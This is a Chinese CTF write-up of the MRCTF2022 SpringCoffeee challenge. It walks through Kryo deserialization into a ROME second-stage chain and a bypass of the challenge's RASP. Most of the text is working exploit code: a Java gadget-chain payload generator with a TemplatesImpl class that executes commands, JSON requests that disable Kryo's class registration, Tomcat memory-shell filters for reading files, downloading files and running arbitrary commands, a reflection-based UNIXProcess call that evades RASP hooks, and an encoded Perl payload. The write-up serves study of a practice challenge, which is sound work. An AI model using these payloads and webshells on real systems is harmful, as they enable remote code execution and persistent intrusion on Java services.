---
title: "MRCTF2022 SpringCoffeee"
slug: igxv95g615dr6e2t
doc_id: 271994374
category: "运行时安全"
path: "运行时安全 / RASP / 攻 / 练习"
created: 2026-05-31 06:38
updated: 2026-06-02 04:02
words: 14394
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/igxv95g615dr6e2t
---
# 前言
考察了Kryo反序列化，rome二次反序列化，jni绕过RASP



**题目环境：**[https://github.com/EkiXu/My-CTF-Challenge/tree/8b75bb9807452596d8d4ef2089d3d056b1961b0d/springcoffee](https://github.com/EkiXu/My-CTF-Challenge/tree/8b75bb9807452596d8d4ef2089d3d056b1961b0d/springcoffee)



<font style="color:rgb(33, 53, 71);">调jar文件的话，解压IDEA打开，把BOOT-INF下classes和lib目录加入库即可丝滑使用</font>

<font style="color:rgb(33, 53, 71);"></font>

# <font style="color:rgb(33, 53, 71);">分析</font>
## 入口点分析
先分析一下controller

fun.mrctf.springcoffee.controller.CoffeeController



在/coffee/order这个路由中，通过<font style="color:#080808;background-color:#ffffff;">kryo.readClassAndObject反序列化coffee中的extraFlavor字段</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780303892746-5336b60b-e764-49a5-acb8-10d340e3ffbd.png)



<font style="color:#080808;background-color:#ffffff;">分析/coffee/demo这个路由</font>

<font style="color:#080808;background-color:#ffffff;">接受客户端传来的JSON字符串raw并解析成JASONObject对象serializeConfig</font>

<font style="color:#080808;background-color:#ffffff;">检查JSON中是否包含polish字段，如果有则创建一个Kryo对象，并遍历其所有以set开头的方法</font>

<font style="color:#080808;background-color:#ffffff;">获取serializeConfig中每个以set开头的方法的值，并调用该方法来设置kryo对象的属性。如果参数类型是引用类型，则实例化参数后再调用方法</font>

<font style="color:#080808;background-color:#ffffff;">使用Kryo对象序列化一个Mocha实例，并将结果写入Byte流，返回Base64编码的对象</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780304845697-5e9b7ccb-3e60-4397-8c80-376d2cbfb010.png)

也就是说如果JASON参数raw传入了polish:true，则会继续遍历raw的key和value去调用Kryo对象的setter方法

入口点分析完了之后，我们来看一下依赖

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780305040639-b710a49c-f640-484f-818f-5352565357ff.png)

有kryo和rome，基本上可以确定存在Kryo反序列化和ROME二次反序列化



## 反序列化分析
用<font style="color:#080808;background-color:#ffffff;">kryo.readClassAndObject进行反序列化，如果传入的序列化对象时HashMap，获取到的序列化器为Mapdeserializer，</font><font style="color:rgb(33, 53, 71);">会触发到HashMap.put进而触发Rome链</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780305407196-7b04b426-04e0-433f-b6c7-226569f01d61.png)

大概调用链如下

```plain
Kryo.readClassAndObject()
➜ MapSerializer.read()
➜ HashMap.put()
➜ ObjectBean.hashCode()
➜ ToStringBean.toString()
➜ SignedObject.getObject()
➜ ObjectInputStream.readObject() (二次反序列化开始)
➜ TemplatesImpl.getOutputProperties()
➜ Runtime RCE
```

<font style="color:rgb(33, 53, 71);">直接随便搞个rome payload如下，用kryo.writeClassAndObject写序列化流：</font>

```plain
package moon5.fun;

import com.esotericsoftware.kryo.io.Output;
import com.esotericsoftware.kryo.io.Input;
import com.rometools.rome.feed.impl.ObjectBean;
import com.rometools.rome.feed.impl.ToStringBean;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xpath.internal.objects.XString;
import com.esotericsoftware.kryo.Kryo;
import org.springframework.aop.target.HotSwappableTargetSource;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.Serializable;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.KeyPair;
import java.security.KeyPairGenerator;
import java.security.Signature;
import java.security.SignedObject;
import java.util.Base64;
import java.util.HashMap;

//or LinkedHashSet.readObject
//HashMap.readObject
//HashMap.putVal
//HotSwappableTargetSource.equals
//XString.equals
//ToStringBean.toString
public class KryoRome {
    private final Kryo kryo;

    public KryoRome() {
        kryo = new Kryo();
        kryo.setRegistrationRequired(false);
        kryo.setInstantiatorStrategy(new org.objenesis.strategy.StdInstantiatorStrategy());

    }
    public static void main(String[] args) throws Exception {
        byte[] code1 = Files.readAllBytes(Paths.get("target/classes/TemplatesImpl_RuntimeEvil.class"));
        TemplatesImpl templatesClass = new TemplatesImpl();
        Field[] fields = templatesClass.getClass().getDeclaredFields();
        for (Field field : fields) {
            field.setAccessible(true);
            if (field.getName().equals("_bytecodes")) {
                field.set(templatesClass, new byte[][]{code1});
            } else if (field.getName().equals("_name")) {
                field.set(templatesClass, "godown");
            } else if (field.getName().equals("_tfactory")) {
                field.set(templatesClass, new TransformerFactoryImpl());
            }
        }
        TemplatesImpl fakeTemplates = new TemplatesImpl();
        ToStringBean toStringBean = new ToStringBean(Templates.class, fakeTemplates);
        XString xString = new XString(null);
//        xString.equals(toStringBean);
        HotSwappableTargetSource hotSwappableTargetSource_InputObj = new HotSwappableTargetSource(toStringBean);
        HotSwappableTargetSource hotSwappableTargetSource = new HotSwappableTargetSource(xString);
//        hotSwappableTargetSource.equals(hotSwappableTargetSource_InputObj);
        HashMap hashMap = new HashMap();
        hashMap.put(hotSwappableTargetSource_InputObj,"godown");
        hashMap.put(hotSwappableTargetSource,"godown");
        Field toStringBean_objField = ToStringBean.class.getDeclaredField("obj");

        toStringBean_objField.setAccessible(true);
        toStringBean_objField.set(toStringBean, templatesClass);

        KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
        kpg.initialize(1024);
        KeyPair kp = kpg.generateKeyPair();
        SignedObject signedObject = new SignedObject(hashMap, kp.getPrivate(), Signature.getInstance("DSA"));

        //二次触发ROME
        SignedObject fakesignedObject = new SignedObject(new HashMap<>(), kp.getPrivate(), Signature.getInstance("DSA"));
        ToStringBean toStringBean2 = new ToStringBean(SignedObject.class, fakesignedObject);
//        xString.equals(toStringBean);
        HotSwappableTargetSource hotSwappableTargetSource_InputObj2 = new HotSwappableTargetSource(toStringBean2);
        HotSwappableTargetSource hotSwappableTargetSource2 = new HotSwappableTargetSource(xString);
//        hotSwappableTargetSource.equals(hotSwappableTargetSource_InputObj);
        HashMap hashMap2 = new HashMap();
        hashMap2.put(hotSwappableTargetSource_InputObj2,"godown");
        hashMap2.put(hotSwappableTargetSource2,"godown");
        Field toStringBean_objField2 = ToStringBean.class.getDeclaredField("obj");

        toStringBean_objField2.setAccessible(true);
        toStringBean_objField2.set(toStringBean2, signedObject);

        KryoRome kryo_MRCTF = new KryoRome();
        String ser = kryo_MRCTF.serialize(hashMap2);

        System.out.println(ser);
        kryo_MRCTF.unserialize(ser);
    }
    public String serialize(Object obj) throws IOException {
        try (ByteArrayOutputStream baos = new ByteArrayOutputStream();
             Output output = new Output(baos)) {
            kryo.writeClassAndObject(output, obj);
            output.close(); // 关闭 Output，确保所有数据写入

            return Base64.getEncoder().encodeToString(baos.toByteArray()); // 转 Base64
        }
    }
    public void unserialize(String base64Str) {
        byte[] bytes = Base64.getDecoder().decode(base64Str); // Base64 解码
        try (ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
             Input input = new Input(bais)) {
            kryo.readClassAndObject(input); // 反序列化
            return;
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }
}
```

恶意代码

```plain
package moon5.fun;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

import java.io.IOException;

public class TemplatesImpl_RuntimeEvil extends AbstractTranslet {

    static {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}

```

构造JJSON字符串

```plain
{
  "extraFlavor": "BASE64_ENCODED_STRING",
  "espresso": 0.7,
  "hotWater": 0.3,
  "milkFoam": 0.2,
  "steamMilk": 0.8
}
```

注入后报错Class is not registered

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780307041669-566c16a0-9ebc-48fa-943e-a82b6ea9bb14.png)

原因是Kryo5.0往上的版本中，<font style="color:#080808;background-color:#ffffff;">registrationRequired字段默认为true，如果设为 true，Kryo 只允许反序列化已注册的类。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780307248521-b3b64b8a-c5f2-4a85-947b-e7543b0d3a48.png)

如果<font style="color:#080808;background-color:#ffffff;">registrationRequired为true，则抛出错误</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780307478385-44df41e0-aec0-476b-84e2-e1b37c06f22b.png)

也就是这里序列化和反序列化以下的对象

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780307563946-bbe34d85-8c3e-4829-b7b8-bae016b1ddf0.png)

## 设置RegistrationRequired值
不难想到，我们可以通过之前的demo路由去修改<font style="color:#080808;background-color:#ffffff;">registrationRequired的值</font>

<font style="color:#080808;background-color:#ffffff;"></font>

<font style="color:rgb(33, 53, 71);">这里新建了一个Kryo并能调用任意单参数setter去设置该Kryo的值，并且spring controller默认单例模式，不管访问多少次路由，也只会创建一个Kryo对象</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780307697773-1c4247ff-41b0-4d02-ac5d-fb8844ee8212.png)



通过/coffee/demo修改值

```plain
{"polish":true,"RegistrationRequired":false}
```

成功修改，继续测试之前的链子

报错无法指定没有无参构造的类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780308893072-ee5a6e97-4748-4e6f-a401-747715a1c400.png)

这里我们可以通过`setInstantiatorStrategy`改变策略。这里不可能策略化的类，但是`springboot`都会带`objensis`依赖，里面存在`org.objenesis.strategy.StdInstantiatorStrategy`标准实例化策略，用于实例化对象而无需调用它们的构造函数。  

```plain
{"polish":true,"InstantiatorStrategy":"org.objenesis.strategy.StdInstantiatorStrategy","RegistrationRequired":false}
```

报错ExtraFlavor无法强转，说明反序列化成功了，并成功弹出了计算器，本地可以打通了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780310597319-e97c99a9-edc4-4ea6-95cc-5d7d8333d7e1.png)



## RASP绕过
docker环境中有Rasp，需要绕过一下

加个内存马测试一下docker，将之前的class文件改成tomcat 内存马就可以了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780369261150-0eb6da08-6b57-447e-90ca-1f042238d5fe.png)

没有成功，改一下内存马，用<font style="color:rgb(33, 53, 71);">URL.openStream读下文件</font>

```plain
    @Override
    public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse,
                         FilterChain filterChain) throws IOException, ServletException {
        System.out.println(
                "TomcatShellInject doFilter.....................................................................");
        String cmd;
        if ((cmd = servletRequest.getParameter("cmd")) != null) {
            ////读文件 ?cmd=file:///etc/passwd or 列目录 ?cmd=file:///
            final URL url = new URL(cmd);
            final BufferedReader in = new BufferedReader(new
                    InputStreamReader(url.openStream()));
            StringBuilder stringBuilder = new StringBuilder();
            String line;
            while ((line = in.readLine()) != null) {
                stringBuilder.append(line + '\n');
            }

            servletResponse.getOutputStream().write(stringBuilder.toString().getBytes());
            servletResponse.getOutputStream().flush();
            servletResponse.getOutputStream().close();
            return;
        }
        filterChain.doFilter(servletRequest, servletResponse);
    }
```

根目录中有flag和readflag，显然需要通过执行readflag才能读到flag

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780369581172-f8d8352a-2455-419b-8ec2-7d04939aa48d.png)

在app目录中有jrasp，确定了需要绕过RASP

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780369635855-4162e75f-88e3-4468-a25c-92e7ed34a17f.png)

再改一下内存马，弄个下载文件的功能

```plain
    @Override
    public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse,
                         FilterChain filterChain) throws IOException, ServletException {
        System.out.println(
                "TomcatShellInject doFilter.....................................................................");
        String cmd;
        if ((cmd = servletRequest.getParameter("cmd")) != null) {
            File file = new File(cmd);

            // 1. 确保文件存在且可读
            if (!file.exists() || !file.isFile() || !file.canRead()) {
                System.out.println("文件不存在或无法读取: " + cmd);
                ((HttpServletResponse) servletResponse).sendError(HttpServletResponse.SC_NOT_FOUND, "文件不存在");
                return;
            }

            // 2. 设置响应头，提供文件下载
            HttpServletResponse response = (HttpServletResponse) servletResponse;
            response.setContentType("application/octet-stream");
            response.setHeader("Content-Disposition", "attachment; filename=\"" + file.getName() + "\"");

            // 3. 读取文件并写入响应流
            try (FileInputStream fis = new FileInputStream(file);
                 OutputStream out = response.getOutputStream()) {
                byte[] buffer = new byte[4096];
                int bytesRead;
                while ((bytesRead = fis.read(buffer)) != -1) {
                    out.write(buffer, 0, bytesRead);
                }
                out.flush();
            } catch (IOException e) {
                System.err.println("文件传输失败: " + e.getMessage());
                ((HttpServletResponse) servletResponse).sendError(HttpServletResponse.SC_INTERNAL_SERVER_ERROR, "文件传输失败");
            }//读文件
        }
        filterChain.doFilter(servletRequest, servletResponse);
    }
```

访问?cmd=/app/jrasp.jar即可下载

是一个attack agent形式的RASP，过滤ProcessImpl

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780370333890-786eefec-8915-4b8d-a857-b6bc3b7de5b7.png)

这个过滤还是很好绕过的，可以使用JNI，也可以使用ProcessImpl的下一层UNIXProcess

这里我们使用反射调用UNIXProccess

```plain
@Override
    public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse,
                         FilterChain filterChain) throws IOException, ServletException {
        System.out.println(
                "TomcatShellInject doFilter.....................................................................");
        String cmd;
        if ((cmd = servletRequest.getParameter("cmd")) != null){
            Class<?> cls = null;
            try {
                cls = Class.forName("java.lang.UNIXProcess");
            } catch (ClassNotFoundException e) {
                throw new RuntimeException(e);
            }
            Constructor<?> constructor = cls.getDeclaredConstructors()[0];
            constructor.setAccessible(true);
            String[] command = {"/bin/sh", "-c", cmd};
            byte[] prog = toCString(command[0]);
            byte[] argBlock = getArgBlock(command);
            int argc = argBlock.length;
            int[] fds = {-1, -1, -1};
            Object obj = null;
            try {
                obj = constructor.newInstance(prog, argBlock, argc, null, 0, null, fds, false);
                Method method = cls.getDeclaredMethod("getInputStream");
                method.setAccessible(true);
                InputStream is = (InputStream) method.invoke(obj);
                InputStreamReader isr = new InputStreamReader(is);
                BufferedReader br = new BufferedReader(isr);
                StringBuilder stringBuilder = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) {
                    stringBuilder.append(line + '\n');
                }
                servletResponse.getOutputStream().write(stringBuilder.toString().getBytes());
            } catch (InstantiationException | NoSuchMethodException | InvocationTargetException |
                     IllegalAccessException e) {
                throw new RuntimeException(e);
            }
            servletResponse.getOutputStream().flush();
            servletResponse.getOutputStream().close();
            return;
        }
        filterChain.doFilter(servletRequest, servletResponse);
    }
    byte[] toCString(String s) {
        if (s == null) {
            return null;
        }
        byte[] bytes  = s.getBytes();
        byte[] result = new byte[bytes.length + 1];
        System.arraycopy(bytes, 0, result, 0, bytes.length);
        result[result.length - 1] = (byte) 0;
        return result;
    }
    private static byte[] getArgBlock(String[] cmdarray){
        byte[][] args = new byte[cmdarray.length-1][];
        int size = args.length;
        for (int i = 0; i < args.length; i++) {
            args[i] = cmdarray[i+1].getBytes();
            size += args[i].length;
        }
        byte[] argBlock = new byte[size];
        int i = 0;
        for (byte[] arg : args) {
            System.arraycopy(arg, 0, argBlock, i, arg.length);
            i += arg.length + 1;
        }
        return argBlock;
    }
```

记住要重启一下环境，否则内存马不会生效

后续readflag也要绕一下，是一个c文件，交给逆向大手子

```plain
perl+-e+%27use+strict%3b%0ause+IPC%3a%3aOpen3%3b%0a%0amy+%24pid+%3d+open3(+%5c*CHLD_IN%2c+%5c*CHLD_OUT%2c+%5c*CHLD_ERR%2c+%22%2freadflag%22+)+or+die+%22open3()+failed!%22%3b%0a%0amy+%24r%3b%0a%24r+%3d+%3cCHLD_OUT%3e%3b%0aprint+%22%24r%22%3b%0a%24r+%3d+%3cCHLD_OUT%3e%3b%0aprint+%22%24r%22%3b%0a%24r+%3d+substr(%24r%2c0%2c-3)%3b%0a%24r+%3d+eval+%22%24r%22%3b%0aprint+%22%24r%5cn%22%3b%0aprint+CHLD_IN+%22%24r%5cn%22%3b%0a%24r+%3d+%3cCHLD_OUT%3e%3b%0aprint+%22%24r%22%27%3b
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780372915109-c2d1d230-8909-4692-b22c-1d522476e54a.png)

做到能执行命令就可以了，这题主要是学习两个反序列化加RASP绕过
